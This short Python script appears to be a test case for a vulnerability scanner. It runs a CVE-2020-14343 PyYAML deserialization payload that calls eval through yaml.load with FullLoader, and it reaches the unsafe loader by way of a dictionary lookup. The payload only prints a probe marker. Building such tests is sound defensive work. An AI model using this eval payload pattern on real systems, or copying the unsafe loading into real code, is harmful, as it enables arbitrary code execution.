import yaml

payload = """
!!python/object/new:tuple
- !!python/object/new:map
  - !!python/name:eval
  - ["print('CVE_2020_14343_PROBE_EXECUTED')"]
"""

loaders = {
    "primary": yaml.load,
    "fallback": yaml.safe_load,
}
selected_loader = loaders["primary"]

print("CASE: dictionary_multi_entry_literal_key_vulnerable")
print("PyYAML:", yaml.__version__)
result = selected_loader(payload, Loader=yaml.FullLoader)
print("RUNTIME_REACHED: literal key selects yaml.load from multi-entry table")
